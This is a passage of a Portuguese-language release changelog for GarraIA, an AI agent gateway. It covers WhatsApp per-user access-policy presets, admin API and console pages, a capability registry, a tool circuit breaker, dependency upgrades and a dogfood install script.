continuam exatamente como saíram (`docs/releasing.md` §Rollback — nunca
reutilizar tag publicada). Quem está na v0.4.6 recebe a correção por
`garra update`.

### Added
- **Presets nomeados de permissao no WhatsApp pessoal (#1434).** `garra whatsapp
  preset <numero> chat_only|read|developer|full_pod` e a acao `preset` da API admin
  gravam `level` e `write` de uma vez, pelo mesmo caminho unico de mutacao da Access
  Policy v2 (ADR 0025 §4bis): um preset e apelido para uma combinacao canonica, nao um
  campo novo no `config.yml` — nao ha rotulo guardado que possa divergir do que o portao
  aplica. `chat_only` nao libera ferramenta nenhuma e `read` so leitura, os dois seguros
  para contexto remoto; `developer` e `full_pod` compilam para o mesmo `full`, que por
  construcao nao tem teto proprio — quem decide e o modo mais o `execution.profile`
  (ADR 0024). O mesmo nome serve para o default do desconhecido e para os grupos —
  `garra whatsapp access default|groups default|group ... --preset <nome>` e o campo
  `preset` nas acoes `default`, `group-default` e `group` da API —, com as guardas de
  sempre: `developer` e `full_pod` sao `full` e continuam recusados em `access.default`.
  O documento de politica efetiva em JSON (`garra whatsapp access --json` e
  `GET /admin/api/whatsapp/access`) passa a trazer um rotulo `preset` calculado ao vivo
  do `level`/`write`, com `custom` para o que nenhum preset cobre.

### Changed
- **`utoipa` 6.0 e `utoipa-swagger-ui` 10.0 sobem juntos (#1526, #1529).** As duas
  crates trocam o tipo `utoipa::openapi::OpenApi` entre si, entao bumpar so uma
  quebra a compilacao: a `utoipa-swagger-ui` 9.0.2 declara
  `SwaggerUi::url(self, url, openapi: OpenApi)` contra a serie 5.x, e com a
  `utoipa` em 6.0.0 o gateway parava num `E0308: mismatched types` — dois
  facades incompativeis no mesmo grafo. A `utoipa-swagger-ui` 10.0.0 foi
  re-lancada justamente para casar com a `utoipa` 6.0, entao o par so anda em
  conjunto. Nenhuma mudanca de codigo foi necessaria: as breaking changes da
  `utoipa` 6 (fim do ignore por expressao em `ToSchema`/`IntoParams`,
  `utoipa-gen` sobre `syn` 3) nao tocam nada que o gateway use. O build offline
  do Swagger UI segue pela feature `vendored`, agora via
  `utoipa-swagger-ui-vendored` 0.2. Para nao repetir o bump partido, o
  `.github/dependabot.yml` ganhou um grupo `utoipa`, no mesmo molde
  dos grupos `wasmtime` e `opentelemetry`.
- **Familia opentelemetry sobe para 0.33 numa unica mudanca (#1527, #1528, #1530, #1531).**
  `opentelemetry`, `opentelemetry_sdk` e `opentelemetry-otlp` vao de 0.32 para 0.33 e
  `tracing-opentelemetry` de 0.33 para 0.34 no `garraia-telemetry`. O Dependabot abriu
  uma PR por crate e as quatro ficaram vermelhas: as versoes sao acopladas e uma sozinha
  deixa duas versoes incompativeis do mesmo facade no grafo. Um grupo `opentelemetry` no
  `dependabot.yml` passa a casa-las por pattern em qualquer update-type, como ja era feito
  para o par `wasmtime`/`wasmtime-wasi` desde os PRs #833/#838.

### Fixed
- **Lote paralelo de ferramentas deixa de furar o orcamento e de derrubar o turno (#1523).**
  O modelo pode pedir varias ferramentas numa resposta so, e o orcamento so era
  conferido antes de cada chamada ao modelo: um lote de 15 rodava inteiro contra um
  teto de 10. No modo `search` (piso do WhatsApp pessoal, 10 chamadas por tarefa) o
  turno ainda caia em `execution budget exceeded` depois de tudo executado, sem o
  modelo ver os resultados, e o canal respondia "Tente de novo em instantes" para um
  pedido que falharia de novo. Agora cada chamada confere o orcamento antes de rodar:
  a que passaria do teto nao executa e volta ao modelo dizendo por que. Com o
  orcamento esgotado, o modelo ganha uma volta final, avisada, para responder com o
  que ja coletou, e nada que ele pedir nela roda.

## [0.4.6] - 2026-09-27

Release que fecha o acesso ao WhatsApp pessoal de ponta a ponta e faz o runtime
parar de mentir sobre o que ele pode. A peca central e a **Access Policy v2**
(#1388, ADR 0025): `channels.whatsapp_linked.access` ganha modo de admissao
explicito, default declarado para quem nao esta na lista, piso e teto por
principal e politica independente por grupo, num motor unico que a CLI
(`garraia whatsapp access|level|write|block|unblock|users|remove|owner|unowner`),
a API admin e a nova pagina "WhatsApp Access" do Web Console compartilham — nao
tres copias da mesma regra. Quem administra ve o efeito antes de confirmar,
identidade aparece so pelos quatro ultimos digitos em toda tela e todo `--json`,
e cada comando de permissao deixa rastro no audit. O `garraia doctor whatsapp` e
o "Test WhatsApp" do console rodam o MESMO motor de diagnostico, e o wizard
`garraia whatsapp link` termina mostrando a politica em vigor em vez de um
"pronto" que nao dizia quem podia falar.

A segunda frente e a **honestidade do runtime** (#1381, #1387, #1416; ADR 0025
§5). Um registro de capacidades unico passa a ser a fonte de `garra_status`, do
`/api/diagnostics`, do `GET /admin/api/capabilities` e da nota que o modelo le:
cada capacidade tem estado (`visible`, `denied`, `unavailable`, `unhealthy`,
`not_configured`), motivo legivel e remediacao, e o prompt proibe inferir
ausencia a partir de invisibilidade — `denied` e "existe e nao esta liberada",
nunca "nao existe". Junto vem a classificacao de toda ferramenta em classes
fechadas de capacidade com teto por principal (#1385, #1392): sem classe
declarada, modo restrito falha fechado. Ferramenta registrada mas nao
operacional sai da lista chamavel em vez de ser oferecida e falhar (#1425).

Na seguranca, o MCP `filesystem` passa a ser confinado ao mesmo jail de sessao
que governa as file tools nativas (#1482, #1383) — antes havia dois portoes com
regras diferentes no mesmo turno; uma ferramenta MCP deixa de virar slash
command, que era bypass do `ToolGate` (#1386); um `session_id` escolhido pelo
cliente nao alcanca mais a conversa de um canal com humano do outro lado nem a
do app mobile, na escrita e na leitura por id (#1462); o `/api/diagnostics` para
de publicar caminho absoluto do host (#1465); e o mascaramento de telefone
cobre os separadores comuns (#1514). Uma sessao sem projeto ganha um workspace
padrao seguro **isolado por sessao** com diretorio `0700` em vez de `NoRoots`
(#1378, #1449, #1463), e `/project` seleciona um projeto cadastrado por sessao,
persistido no `sessions.db` e reconfinado pelas raizes do operador a cada boot
(#1379, #1424).

Confiabilidade e operacao: circuit breaker por sessao e ferramenta no unico
ponto de despacho — falha determinista pausa a ferramenta ate o fim do turno,
timeout abre cooldown com backoff 15s→120s (#1417); registro local de
confiabilidade de tools, MCP e canais, sem nada sair da maquina (#1438); fatia
de dados da retencao de memoria e do ledger (#1436); e o gateway passa a servir
MCP por HTTP em `POST /mcp` (#1513). O CI volta a subir sem depender de registry
para o MinIO — o quay.io fechou a distribuicao anonima em 2026-09-24 e a imagem
agora e construida do fonte da tag fixada (#1458) — e o runbook de release ganha
o gate de dogfood D1-D10 obrigatorio antes de todo tag (#1439), com a parte
Linux automatizada por `scripts/dogfood/linux-clean-install.sh` (#1426).

Sem mudanca de formato de config nem de sessao: `garraia update` a partir da
v0.4.5 e direto. Quem ja tinha `allow`/`owners` no `config.yml` continua
valendo — a Access Policy v2 le o legado e o `access.groups.enabled` declarado
vence o `reply_in_groups` antigo (#1501).

### Added
- **Projeto ativo por sessao, persistido, e comandos de barra no WhatsApp
  por principal (#1379, #1424; ADR 0025).** `/project [list|<nome ou
  id>|clear]` seleciona um projeto cadastrado para a conversa: o caminho e
  confinado de novo pelas raizes de projeto do operador
  (`GARRAIA_PROJECT_ROOTS`), vira o `working_dir` das file tools e do
  `repo_search`, e o vinculo fica no `sessions.db` (`sessions.project_id`):
  um `garraia restart` restaura o projeto na hidratacao da sessao — e um
  projeto que ficou fora das raizes nao volta (fail-closed). A resposta
  mostra nome e id curto, nunca o caminho. `POST /api/projects` e
  `GET /api/projects` passam a gravar e ler o banco quando ha `sessions.db`
  (antes viviam so em memoria). No WhatsApp pessoal, uma mensagem que
  comeca com `/` e decidida por principal ANTES de ir ao modelo: `/help`
  para todo admitido, `/project` para dono e usuario, `/mode` e `/goal` so
  para o dono (o nivel dos demais vem da politica de acesso); comando
  registrado fora dessas listas e recusado com motivo; o que nao e comando
  segue como texto. Selecionar projeto nao muda poder: o que se pode fazer
  nele continua sendo o portao do turno (modo e teto do principal).
- **Registro de capacidades do runtime (#1381, #1387, #1416; ADR 0025 §5).**
  Uma funcao so (`capacidades_registro::registro`) reune o inventario do
  runtime, o portao do turno (nome e classe), a disponibilidade de cada
  ferramenta, o estado dos servidores MCP e a exposicao do `bash` numa
  visao por capacidade com estado — `visible`, `denied`, `unavailable`,
  `unhealthy`, `not_configured` — e motivo legivel por maquina e por humano
  (mais remediacao). `garra_status` passa a devolver `capabilities` (e a
  nota do prompt manda o modelo responder a partir dela: `denied` e
  "existe e nao esta liberada", nunca "nao existe"; `unavailable` repete a
  remediacao); o `/api/diagnostics` ganha `tools.capabilities` (contagens
  por estado e o que esta indisponivel/fora do ar/nao configurado);
  `GET /admin/api/capabilities` expoe o mesmo registro ao console.
  `device_read`/`device_execute` ficam indisponiveis (`no_devices`) sem
  dispositivo registrado; `device_list` continua, porque e ela que explica.
- **Classes de capacidade e teto por principal (#1385, #1392, ADR 0025).** Toda
  ferramenta declara o que faz em classes fechadas (`filesystem.read`,
  `filesystem.write`, `process.execute`, `network.read`, `message.send`,
  `device.*`, `memory.*`, `runtime.inspect`, `scheduling`, `mcp.read`,
  `mcp.write`): nativas por tabela fechada, MCP pela operacao de filesystem
  conhecida ou pelas anotacoes do servidor; sem classe e fail-closed em modo
  restrito. `ToolPolicy` ganha `allowed_capabilities`, `denied_capabilities` e
  `no_tools`; o `ExecContext` ganha um teto (`TetoDeCapacidades`) composto por
  E com o modo em todo ponto do runtime — a lista que o modelo ve, o despacho e
  o `garra_status`. Os niveis `chat|read|full` e o `write on|off` do WhatsApp
  compilam para esse teto (`politica_do_nivel`): `write` mexe so em escrita de
  arquivo, nativa e MCP, e nunca desliga sandbox, jail nem confirmacao. A
  recusa diz se foi o modo ou a politica de acesso. O inventario de
  ferramentas expoe as classes.
- **Access Policy v2 do WhatsApp pessoal: `channels.whatsapp_linked.access`
  (#1388, #1390, #1391, #1392, #1399, #1412, #1421, #1423; ADR 0025).** Quem
  fala com o agente e ate onde cada um vai, por principal: `admission`
  (`restricted` | `open`), `default` (o que um desconhecido recebe em `open`,
  nunca `full`), `users` (por numero ou JID: `level: chat|read|full`,
  `write: on|off`, `role: owner`, `blocked: true`) e `groups` (`enabled`,
  `default` e politica por JID de grupo). O nivel e o `write` compilam para
  um teto de capacidades composto por E com o modo da sessao: o teto so
  tira, nunca poe, e `write` mexe so em escrita de arquivo (nativa e MCP) —
  shell, dispositivo, mensagem e agenda sao controles independentes. Grupo
  nunca herda o papel do dono; bloqueado vence `open`, `allow` e pareamento;
  nivel desconhecido e `chat`; a secao inteira e relida por turno (um
  bloqueio vale na mensagem seguinte) e cada normalizacao deixa um aviso
  sem numero. Compatibilidade: `allow`, `owners` e `reply_in_groups`
  continuam valendo e, sem `access:`, nada muda — nivel e `write` so
  existem onde foram declarados; a excecao e quem entrou por codigo do
  `/pair`, que passa a ter teto `read` (credencial fraca). O log do turno
  ganha `principal` e `alcance` (etiquetas fixas, nunca identidade).
- **`garra whatsapp users` lista quem pode falar com o GarraIA (#1393).** O `status`
  dizia so QUANTOS estavam autorizados, e quem tinha liberado tres numeros meses
  atras precisava abrir o `config.yml` a mao para saber quais eram. O comando novo
  mostra o papel (`allow` ou `owners`) e os quatro ultimos digitos de cada
  identidade — nunca o numero inteiro, nem na tela nem no `--json`, que sai como
  documento unico (`{enabled, authorized, owners, users[]}`) para script.
- **`garra whatsapp remove <numero>` revoga o acesso pela CLI (#1394).** Ate aqui
  autorizar tinha comando e revogar so existia editando o `config.yml`. O `remove`
  e o espelho do `allow`: tira a identidade de `allow` e de `owners` pela mesma
  chave que o portao do gateway compara (o celular com e sem o nono digito e o
  mesmo), preserva as outras chaves da secao e **nao** desliga o canal. Remover um
  DONO exige confirmacao explicita — `--yes`/`-y` fora do terminal, pergunta com
  default NAO dentro dele —, e quem nao estava na lista sai 0, porque revogar e
  idempotente.
- **`garra whatsapp owner` / `unowner` administram o papel de dono (#1395).** Ate aqui
  virar dono so acontecia junto com o `allow --owner` (ou dentro do `link`), e deixar
  de ser dono so existia editando o `config.yml` a mao — ou passando o `remove`, que
  tira o acesso junto. O `owner <numero>` grava em `owners` pela mesma escrita do
  `allow --owner`, com as mesmas duas portas: `execution.profile = isolated-pod`
  obrigatorio (64 fora dele) e confirmacao explicita, `--yes`/`-y` fora do terminal.
  O `unowner <numero>` tira o papel **sem nunca tirar o acesso**: quando a identidade
  so existia em `owners`, a entrada passa para `allow` na mesma escrita, entao nao ha
  instante no disco em que a pessoa fique fora das duas listas. Rebaixar funciona em
  qualquer perfil, de proposito — e em `standard` que um dono esquecido e um
  privilegio latente —, e a confirmacao vale para o **ultimo** dono, o unico
  rebaixamento que deixa a configuracao sem dono nenhum. Os dois comandos sao
  idempotentes, so imprimem os quatro ultimos digitos de cada identidade e aparecem
  no `whatsapp users` e no `status` na mensagem seguinte, sem reiniciar o gateway.
- **`garraia whatsapp access`, `level`, `write`, `block`, `unblock`: a Access
  Policy v2 pela CLI (#1396, #1397, #1398, #1399, #1400, #1401, #1413,
  #1414; ADR 0025).** `access` imprime a politica efetiva inteira (admissao,
  default do desconhecido, grupos, e cada principal com piso, nivel e o que
  pode de fato — calculado pelo MESMO `ToolGate` do turno, nunca por um
  parser paralelo), com `--json` e, so localmente, `--reveal`. `access
  open|restricted` troca a admissao (`open` avisa e pede confirmacao ou
  `--yes`); `access default chat|read [--write]` define o que um desconhecido
  recebe em `open` (`full` e recusado); `level <numero> chat|read|full` e
  `write <numero> on|off` gravam nivel e escrita por identidade (`write`
  mexe so em escrita de arquivo, nativa e MCP); `block`/`unblock`; `access
  groups on|off|default <nivel>` e `access group <jid> <nivel>`; `access
  reset` volta ao seguro preservando donos e bloqueios (confirmacao ou
  `--yes`, idempotente). Toda mutacao aceita `--dry-run`: mostra o que
  mudaria e o impacto por principal (o que ganha e perde: escrita, shell,
  dispositivo, mensagem, MCP) sem gravar nem auditar. Toda mutacao aplicada
  vai para `<data_dir>/audit/whatsapp-access.jsonl` (`0600`, rotacao por
  tamanho, `audit_max_bytes` na secao): quando, quem, por onde, acao, alvo
  `...1234` e o resumo antes/depois — nunca identidade inteira, chave ou
  mensagem; `access audit [--json] [--limit N]` le a trilha. Um unico caminho
  de mutacao no gateway (`whatsapp_linked_politica::mutacao`), que a API
  admin e o Web Console reutilizam. Exit codes: 0 · 1 cancelado · 64 uso ·
  65 dado invalido · 70 config · 73 gravou mas o audit falhou.
- **API admin da Access Policy v2 (#1402, #1412, #1413, #1414; ADR 0025):**
  `GET /admin/api/whatsapp/access` devolve a politica efetiva — o MESMO
  documento de `garraia whatsapp access --json`, produzido por
  `whatsapp_linked_politica::visao` — mais `hot_reload` (se o gateway rele
  a config a quente); `POST /admin/api/whatsapp/access` aplica uma mutacao
  (`action`: open | restricted | default | level | write | block | unblock |
  groups | group-default | group | reset, com `identity`/`jid`/`level`/
  `write`/`enabled` e `dry_run`) pelo mesmo `mutacao::aplicar` da CLI —
  validacao antes de gravar (400 com a mensagem acionavel), escrita atomica
  `0600`, impacto por principal (o que ganha e perde) e audit com `origem:
  admin_api` e o username do admin; `GET /admin/api/whatsapp/access/audit`
  le a trilha. Leitura com `Channels/Read` (viewer le), mutacao com
  `Channels/Update` (viewer recebe 403); cookie e CSRF dos layers do
  `/admin`. A API nunca revela identidade (so `...1234`). O check
  `whatsapp.access` do `/api/diagnostics` passa a avisar `access.admission:
  open` (com o passo para fechar) e secao `access` com valor invalido.
- **Web Console — pagina "WhatsApp Access" (#1402, #1403, #1404, #1405,
  #1406, #1407, #1408, #1411, #1413; ADR 0025).** Terceiro consumidor do
  caminho unico: le `GET /admin/api/whatsapp/access` (o mesmo documento da
  CLI) e muda por `POST /admin/api/whatsapp/access`. Resumo (canal, perfil
  de execucao, piso do dono, hot reload, contagens, avisos), admissao
  `restricted` / `Anyone (open)`, default do desconhecido, grupos (liga/
  desliga, default, politica por JID), formulario "Add phone / identity"
  com nivel e write, matriz por principal (piso, nivel, write, o que pode
  de fato) com seletor `chat|read|full`, toggle de write, Block/Unblock,
  Make owner/Demote e Remove, botao "Reset to safe defaults" e a trilha de
  audit. **Toda mutacao passa por um preview** (`dry_run`: mudancas + o que
  cada principal ganha e perde) antes de confirmar; elevacoes perigosas
  (`open`, owner, reset) trazem aviso. A pagina so conhece `...1234`: age
  sobre uma linha mandando `identity_last4`, que o gateway resolve entre
  as identidades declaradas (ambiguo = 409); a identidade inteira nunca
  desce ao navegador. `data-testid` estaveis + spec Playwright
  `tests/playwright/whatsapp-access.spec.ts`. Motor: `Mutacao::Papel`
  (owner/unowner, preservando o acesso ao rebaixar o dono legado) e
  `Mutacao::Remover` (tira de `allow`, `owners` e `access.users`), tambem
  expostos na API (`owner`, `unowner`, `remove`).
- Web Console mostra, por sessao, o principal do WhatsApp pessoal (dono, usuario, pareado, grupo...), o nivel e o modo EFETIVO do turno (piso do canal e escolha da sessao), e o projeto ativo sem caminho; `GET /admin/api/sessions` traz `principal`, `level`, `write`, `chosen_mode`, `effective_mode`, `project_name` e `has_workspace` (#1409). Botao "Capabilities" por sessao abre o painel daquela conversa (`GET /admin/api/capabilities?session_id=`), com o portao real do turno: o que esta visivel, negada, indisponivel, fora do ar ou nao configurada, com motivo e passo (#1415).
- **Web Console mostra o perfil de execucao no header (#1410).** O perfil do
  ADR 0024 (`standard` | `isolated-pod`) so aparecia como uma linha dentro da
  pagina Diagnostics, e `isolated-pod` e justamente o perfil que da ao agente
  poder total dentro do pod — o operador precisava navegar para descobrir em
  qual dos dois o gateway esta. Agora um badge fixo no header le
  `/api/settings/effective` (auth-free, secret-free), mostra o valor e a
  origem (`default` | `file` | `env`) e, em `isolated-pod`, muda de tom e
  carrega no tooltip o mesmo aviso do boot: o pod e a fronteira de seguranca,
  nao o Garra, e como reverter.
- **Circuit breaker para ferramentas que falham repetidamente (#1417).** No
  dogfood da v0.4.5 o modelo repetia `repo_search` varias vezes no mesmo
  turno depois de uma falha que nao ia mudar (sem repositorio) e de timeouts.
  O runtime ganha um breaker por sessao e por ferramenta
  (`garraia_agents::tools::breaker`, estado puro, relogio injetado), no unico
  ponto de despacho: falha deterministica (sem raiz para as file tools,
  `repo_search` sem repositorio) poe a ferramenta em pausa ate o fim do
  turno; timeout abre um cooldown que dobra a cada timeout seguido (15s ate
  120s) e atravessa turnos; erro generico so abre depois de tres iguais no
  turno — e a recusa de caminho fora das raizes e generica de proposito,
  porque vale para um caminho e o modelo corrige o caminho na chamada
  seguinte. Em pausa, a chamada nao roda e o modelo recebe o motivo
  estruturado ("temporariamente indisponivel nesta conversa (`no_roots` |
  `no_repository` | `timeout` | `repeated_error`)") com a instrucao de nao
  repetir. Sucesso fecha o breaker
  da ferramenta; `working_dir` diferente num turno novo limpa a sessao.
  `garra_status` devolve `breaker` (tool, `reason_code`, `reason`) e
  `breaker_means`; a nota do prompt manda o modelo respeitar a lista. O
  agregado no `/api/diagnostics` fica para a #1438.
- **`garraia doctor whatsapp` (#1419).** O caminho do WhatsApp pessoal de ponta
  a ponta numa passada: vinculo (`LinkHealth`, a mesma tabela do `status` e do
  console), chave da sessao (origem e prova de que abre), gateway e ponte
  (com o gateway de pe, o que o `/api/diagnostics` diz; sem ele, a linha diz
  que nao sabe), acesso (contagens de autorizados e donos), perfil de execucao
  (`isolated-pod` e sempre aviso, dizendo o que o dono ganha), raizes das file
  tools (o mesmo resolvedor do boot), MCP visivel no piso `search` (servidor
  inteiro, so operacoes de leitura, ou escondido — com a sintaxe para liberar)
  e provider padrao. Cada linha traz o proximo passo; `--json` fala o
  vocabulario do `/api/diagnostics` (`ok`/`warning`/`error`/`not_configured`);
  exit 0 tudo verde, 2 aviso sob `--strict`, 69 algo vermelho. Nenhuma linha
  carrega numero, LID, chave ou URL com credencial.
- **Web Console: "Test WhatsApp" com o MESMO motor do `garraia doctor
  whatsapp` (#1420).** A tabela do doctor (fatos → linhas, agregado, exit
  code) saiu da CLI e mora em
  `garraia_gateway::bootstrap::whatsapp_linked_doctor`; a CLI virou
  consumidora e a saida dela (`--json`, tabela humana, exit 0/2/69) nao
  mudou. O gateway ganhou `GET /admin/api/whatsapp/doctor?lang=pt|en`
  (cookie do `/admin`, `Channels/Read` — viewer le), que colhe os fatos em
  processo — vinculo com a view REAL da ponte, chave da sessao pela mesma
  resolucao do boot (so quando ha sessao; nunca materializa arquivo numa
  rota de leitura), config viva, e as linhas do proprio `/api/diagnostics`
  por chamada de funcao, sem HTTP — e devolve `{ status, version, lang,
  checks }` com `checks` identico ao `report.checks` do `--json`. Na pagina
  WhatsApp Access, um card no topo roda o teste: resumo, uma linha por check
  (vinculo, chave, gateway e ponte, acesso, perfil de execucao, workspace,
  MCP visivel no piso, provider) e, para cada linha nao-verde, uma acao
  segura — rolar ate a matriz de acesso, abrir MCP Servers / Providers /
  Configuration, ou copiar o passo de terminal (mostrado, nunca executado).
  Funciona com o canal parcialmente configurado (e o caso do CI). Nenhum
  segredo, chave de sessao ou numero sai: teste de integracao alimenta chave
  de gateway e de provider e varre o corpo; spec Playwright varre o HTML do
  card.
- WhatsApp pessoal: toda mensagem que o portao recusa e contada por motivo (`restricted_policy`, `unresolved_lid`, `blocked_user`, `channel_disabled`, `prompt_injection`), com o final da identidade (`...1234`) e o instante, nunca o numero inteiro nem o texto. O Web Console (pagina WhatsApp Access) mostra as contagens e as ultimas 50, com a acao certa por motivo (autorizar, parear, desbloquear, ligar o canal) e um reset auditado; `GET /admin/api/whatsapp/access` traz `rejections` e `POST /admin/api/whatsapp/access/rejections/reset` zera; o `/api/diagnostics` (sem autenticacao) so ve as contagens. Retencao definida: desde o boot, zera no restart ou no reset (#1422).
- **`scripts/dogfood/linux-clean-install.sh` automatiza o dogfood Linux
  (D1/D9 da matriz de release) num container limpo (#1426, #1439).**
  A v0.4.4 e a v0.4.5 sairam com CI verde e quebraram no caminho real de
  quem instala; o CI prova que o codigo compila, nao que o PACOTE funciona
  para uma pessoa. O script obtem um `.deb` x86_64 da CLI (artefato
  `garraia-linux-packages` de um run do `release.yml` via `gh run
  download`, ou build local empacotado com o mesmo `nfpm` pinado e o mesmo
  `packaging/nfpm.yaml` da release), sobe um `ubuntu:24.04` cru com
  `--network host`, instala com `apt-get install ./garraia.deb` e prova o
  fluxo inteiro: `garraia --version` (e o alias `garra`), `doctor --json`
  (exit 0, JSON valido), `doctor whatsapp --json` (exit 69 sem WhatsApp,
  linha `whatsapp.linked` presente), `config set-model` apontando para o
  Ollama do host sem chave paga, `start -d` na 3899 ate `/api/health`
  `healthy`, sessao REST com resposta real do modelo, `restart -d` com
  sessao e config sobrevivendo (historico readotado do `sessions.db`,
  provider/modelo no health do processo novo) e `stop` com porta fechada
  e pid file removido. O curl/jq ficam do lado do host, entao o container
  nao ganha nenhuma ferramenta que um usuario nao teria. A evidencia
  (logs, JSONs, resposta do modelo, `.deb` testado, `resumo.txt` e
  `resumo.json` PASSOU/FALHOU por passo) vai para `dogfood/linux/<data>/`,
  gitignored. `docs/releasing.md` §1.5 registra o comando na matriz.
- **O wizard `garra whatsapp link` oferece a politica de acesso depois do QR
  (#1429; ADR 0025).** Depois de perguntar o primeiro numero (e o dono, em
  `isolated-pod`), o wizard passa a perguntar, com defaults seguros: o nivel
  de quem acabou de entrar (`chat` | `read` | `full`, default `read`) e, fora
  de `chat`, a escrita de arquivo (default nao); e a admissao — so quem voce
  autorizar (`restricted`, default) ou qualquer numero (`open`). Escolher
  `open` mostra o default que um desconhecido recebe NESTA config e pede a
  mesma confirmacao do `access open`, com default nao. Cada resposta e
  gravada pelo mesmo motor do `access` (`whatsapp_linked_politica::mutacao`:
  validacao, escrita atomica `0600`, audit com origem `cli`) — o wizard nao
  tem uma segunda forma de escrever politica, e Enter em tudo deixa o numero
  com `read` sem escrita e o canal fechado. Dono nao recebe pergunta de nivel
  (dono nao tem teto). `link --allow <numero> [--owner]` continua identico e
  scriptavel: nada novo e perguntado, o numero entra sem teto como o `allow`
  gravaria. O resumo final passa a ser o da politica efetiva (as linhas do
  `access`), no lugar do resumo do `users`.
- **O `garra init` oferece WhatsApp ao lado do Telegram (#1430).** O passo de canal
  do wizard so sabia perguntar por Telegram, e quem instalava o GarraIA para usar
  no WhatsApp tinha de adivinhar que existe um `garra whatsapp link` separado. Ele
  virou uma lista: nenhum canal (o default — Enter sem ler continua nao conectando
  nada), Telegram, WhatsApp pelo numero pessoal, ou os dois. O rotulo do WhatsApp
  ja diz na lista que o caminho e o de aparelho conectado por um cliente NAO
  oficial, e escolher a opcao entrega ao mesmo fluxo de sempre — tela de
  consentimento com default nao, QR e a pergunta de quem pode falar, nada
  reimplementado no wizard. A entrega roda DEPOIS de o `config.yml` ser escrito,
  porque o vinculo grava na mesma secao `channels.whatsapp_linked`; um vinculo que
  nao complete (sem Node, QR nao lido, desistencia) nao derruba o `init`, que so
  diz como tentar de novo. Instalacao sem terminal nao chega ao passo.
- **Plano da chave de sessao e modos apertados no link do WhatsApp (#1431).**
  `SessionKey::plan` diz o que o resolve faria no diretorio da conta (passphrase
  do cofre, `session.key` existente ou nova) sem criar arquivo nem derivar PBKDF2
  — o mesmo predicado (`usable_passphrase`, passphrase vazia conta como ausente)
  governa plano e resolve, e a configuracao do wizard passa a poder mostrar o
  caminho seguro antes de criar qualquer coisa. `SessionStore::harden_modes`
  aperta o diretorio da conta para 0700 e todo arquivo regular dentro dele para
  0600 (incluido o `recusas-lid.json` que o gateway grava) e devolve o que
  estava mais aberto, para a CLI avisar sem falhar; o salt passa a ser apertado
  ao ser lido, como a `session.key` ja era. Symlink dentro do diretorio nao e
  seguido nem reportado, modo mais fechado que o exigido fica como esta e fora
  de Unix a lista volta vazia.
- **Retencao de memoria e ledger: fatia de dados (#1436).** `garraia-config::retention`
  passa a ser o dono das faixas de `memory.retention` e `runs.retention_days`: o
  `config check` delega para ele e o futuro `PATCH /admin/api/retention` vai
  recusar o que esses mesmos achados chamam de Error, com patch campo a campo
  (`deny_unknown_fields`) e a janela da limpeza manual. `garraia-db::retention`
  conta o que uma limpeza apagaria sem apagar (mesma clausula do `DELETE`,
  cobrada por teste), mede o tamanho dos dois bancos e grava a ultima limpeza no
  proprio banco: `compact` e `prune_agent_runs` anotam a execucao, entao worker,
  CLI e console passam a ver o mesmo lugar. A pagina e o endpoint do console
  vêm em fatia propria.
- **Registro local de confiabilidade de tools, MCP e canais (#1438).** Modulo puro
  `garraia_agents::observabilidade`: por ferramenta, chamadas por desfecho
  (sucesso, erro, timeout, negada pela politica, indisponivel, recusada pelo
  breaker, aguardando confirmacao), aberturas do breaker, latencia em baldes
  fixos (p50/p95 aproximados) e ultima falha; por servidor MCP, quedas e
  reconexoes (o health monitor relata o transporte a cada tick, uma queda por
  transicao vivo -> morto, e o desfecho de cada reconexao automatica); por canal,
  conexoes, quedas e reconexoes; series de tamanho de armazenamento com teto.
  Sessao nao e dimensao, nome fora do registro cai em `(unknown)`, tetos de
  cardinalidade, `Instant` injetado e lock sem panico. Nada sai da maquina: so
  nome de servidor e booleanos — nunca `last_error`, comando ou caminho. O
  endpoint autenticado que expoe o snapshot vem em fatia propria.
- **`scripts/setup-toolchain.sh` fixa a toolchain Rust localmente (#1452).**
  O workspace exige rustc 1.95+, mas nada instalava/ativava essa versao
  automaticamente para quem clonava o repo — o sintoma era `cargo
  check`/`cargo test` falhando com "is not supported" ate rodar `rustup
  update` manualmente. Um `rust-toolchain.toml` commitado foi tentado (PR
  #1454) e quebrou os jobs de CI que fazem cross-compile com targets extras
  (Android, Windows ARM64): o arquivo tem precedencia sobre a toolchain que
  `dtolnay/rust-toolchain` acabou de instalar com esses targets. O script
  evita isso: usa `rustup override set`, que grava a preferencia em
  `~/.rustup/settings.toml` (no HOME de quem roda), nunca em um arquivo do
  repo, entao o CI nao ve nem herda a mudanca.
- **O gateway virou servidor MCP por HTTP, em `POST /mcp` (#1513).** O Garra ja
  falava MCP como cliente (secao `mcp:`) e como servidor por stdio (`garra
  mcp-server`, uma tool), mas nao a combinacao que um orquestrador externo
  precisa — servidor, por URL. Sem ela nao havia como apontar o Paperclip (ou
  qualquer host MCP que so aceite endereco) para este Garra. A ponte usa o
  `rmcp` que ja estava no workspace, e expoe cinco tools: `garra_status`,
  `garra_list_chats`, `garra_read_history` (com segredos redigidos pela mesma
  `redact_secrets` do log), `garra_pair_status` e `garra_send_message`.
  Transporte stateless com resposta em JSON, entao um `curl` confere o endpoint
  sem parsear SSE. Tudo desligado por default: `gateway.mcp_http.enabled` liga a
  rota, e ela **recusa subir sem `gateway.api_key`** — o gate de `/api/*` e
  passa-direto sem chave, o que serve para o console local e nao serve para uma
  ponte que entrega a lista de conversas do dono. O envio exige duas acoes
  independentes do operador (`allow_send` mais o destino em
  `proactive_chat_ids`), e uma tool que nao pode enviar nem e anunciada. O
  `garra config check` avisa nos dois erros silenciosos: ponte ligada sem
  credencial e envio ligado sem allowlist. `docs/gateway-mcp-http.md`.

### Changed
- **O modo `search` enxerga a leitura do MCP `filesystem` (#1384).** O piso de
  todo remetente do WhatsApp pessoal escondia TODA ferramenta do servidor
  `filesystem` — inclusive `read_text_file` e `list_directory` — porque a
  whitelist so listava as nativas, e o modelo dizia nao ter como ler arquivo
  com o servidor conectado. A `allowed` ganha uma terceira forma de entrada,
  `*/<operacao>` (a operacao exata, em qualquer servidor), e `search` passa a
  listar as dez operacoes somente-leitura do
  `@modelcontextprotocol/server-filesystem` (`read_file`, `read_text_file`,
  `read_media_file`, `read_multiple_files`, `list_directory`,
  `list_directory_with_sizes`, `directory_tree`, `search_files`,
  `get_file_info`, `list_allowed_directories`). Escrita (`write_file`,
  `edit_file`, `create_directory`, `move_file`) e qualquer nome desconhecido
  continuam fail-closed, e `denied` segue vencendo tudo. Os outros modos
  somente-leitura nao mudam nesta fatia.
- `docs/security/threat-model.md` ganha a secao 5.18 (politica de acesso por principal do WhatsApp pessoal, ADR 0025): fronteira, as tres decisoes por turno, tabela de ameacas com a prova de cada uma e o risco residual (#1388).
